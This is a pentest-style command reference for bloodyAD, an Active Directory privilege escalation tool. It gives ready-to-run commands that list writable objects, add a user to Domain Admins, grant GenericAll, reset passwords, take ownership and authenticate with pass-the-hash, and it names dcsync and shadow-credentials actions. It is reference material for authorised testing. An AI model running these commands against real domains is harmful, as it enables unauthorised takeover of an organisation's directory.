# Introduction

+ bloodyAD is an Active Directory privilege escalation framework. It makes LDAP calls to a domain controller.
+ It supports cleartext password, pass-the-hash, pass-the-ticket, and certificate authentication.
+ It can use a SOCKS proxy. This lets you run it through a pivot such as `ligolo-ng` or `chisel`.
+ The commands are grouped by action: `get`, `add`, `set`, `remove`, and `msldap`.
+ It is a fast replacement for many manual AD admin scripts. It changes real directory objects.
+ Use it only on a domain that you own, or that you have written permission to test.

# How it works

```
 bloodyAD (LDAP client)  --- LDAP / LDAPS --->  Domain controller
   |  authenticate: password / NT hash / ticket / cert
   |  change: password, group members, ACLs, delegation, DNS, ...
   v
 object changes take effect at once in Active Directory
```

+ bloodyAD finds paths with `get writable`. Then it uses `add`, `set`, or `remove` to use a path.
+ Some changes need a new Kerberos ticket before you see the effect. Request a new ticket for the target user.

# Commands

1. **Install on Kali:**
```bash
$ sudo apt install bloodyad
```

2. **Show the help of the tool and of one category:**
```bash
$ bloodyAD -h
$ bloodyAD -H 10.10.10.10 -d bloody.local -u admin -p 'PASSWORD' add -h
$ bloodyAD -H 10.10.10.10 -d bloody.local -u admin -p 'PASSWORD' get -h
```

3. **List the objects that your user can write:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get writable
```

4. **Show the writable attributes of each object:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get writable --detail
```
+ Look for `DACL`, `OWNER`, `WRITE`, and `CREATE_CHILD` on useful objects.

5. **Read the LDAP attributes of one object:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get object 'john.doe'
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get object 'DC=bloody,DC=local' --attr ms-DS-MachineAccountQuota
```

6. **Show group membership and child objects:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get membership john.doe
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get children 'OU=Staff,DC=bloody,DC=local'
```

7. **Search LDAP and dump readable DNS records:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get search '(&(objectClass=user)(adminCount=1))'
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' get dnsDump
```

8. **Add a user to a group:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' add groupMember 'Domain Admins' john.doe
```
+ This needs `AddMember`, `AddSelf`, `GenericAll`, or a similar right on the group.

9. **Give a user full control of a target object:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' add genericAll 'CN=Target,OU=Staff,DC=bloody,DC=local' john.doe
```

10. **Reset a user password:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' set password john.doe 'NewPassword123!'
```

11. **Change the owner of an object:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p 'PASSWORD' set owner 'OU=Servers,DC=bloody,DC=local' john.doe
```

12. **Use pass-the-hash:**
```bash
$ bloodyAD -H 10.10.10.10 -d bloody.local -u jane.doe -p ':70016778cb0524c799ac25b439bd6a31' get writable
```
+ The leading `:` tells bloodyAD that `-p` is an NT hash, not a password.

13. **Use Kerberos and LDAPS:**
```bash
$ bloodyAD -H dc01.bloody.local -d bloody.local -u jane.doe -k -s get writable
```
+ `-k` uses the Kerberos cache. `-s` uses LDAP over TLS.

## Options

+ `-H, --host <host>` — host name or IP of the domain controller.
+ `-i, --dc-ip <ip>` — IP of the domain controller, if `--host` does not resolve.
+ `-d, --domain <domain>` — the domain.
+ `-u, --username <user>` — the user name.
+ `-p, --password <secret>` — the password, an `LM:NT` hash, or a key. Prefix a hash with `:`.
+ `-k, --kerberos` — use Kerberos. You can add `kdc=`, `ccache=`, `kirbi=`, or `keytab=` values.
+ `-f, --format <type>` — format of the secret: `b64`, `hex`, `aes`, `rc4`, or `default`.
+ `-c, --certificate <key:cert>` — use Schannel or PKINIT certificate authentication.
+ `-s, --secure` — use LDAP over TLS (LDAPS/GC).
+ `--gc` — connect to the Global Catalog.
+ `--dns <ip>` — DNS server for AD name resolution.
+ `-t, --timeout <seconds>` — connection timeout.
+ `--json` — print results as JSON.
+ `-v, --verbose <level>` — `QUIET`, `INFO`, `DEBUG`, or `TRACE`.

## Command groups

+ `get`: `children`, `dnsDump`, `membership`, `object`, `search`, `writable`.
+ `add`: `computer`, `dcsync`, `dnsRecord`, `genericAll`, `groupMember`, `rbcd`, `shadowCredentials`, `uac`, `user`.
+ `set`: `password`, `owner`, and other attribute changes.
+ `remove`: remove members and rights.
+ `msldap`: raw MSLDAP operations for diagnostics.

## Notes

+ Kali: `sudo apt install bloodyad`.
+ Arch: `pipx install bloodyAD` (the project is written in Python).
+ The changes are live. Record each change and the object before you run it, so that you can undo it.
+ A Kerberos ticket is a snapshot of the account rights. If you add a group member or a right, ask for a new ticket.
+ LDAPS (`-s`) is safer on an untrusted network because the LDAP traffic is encrypted.
+ `add dcsync`, `add shadowCredentials`, `add rbcd`, and `set password` can give full domain control. Use them only inside the agreed scope.
+ For multi-step paths, the upstream project also offers `autobloody`. It is a separate tool and a separate repository.
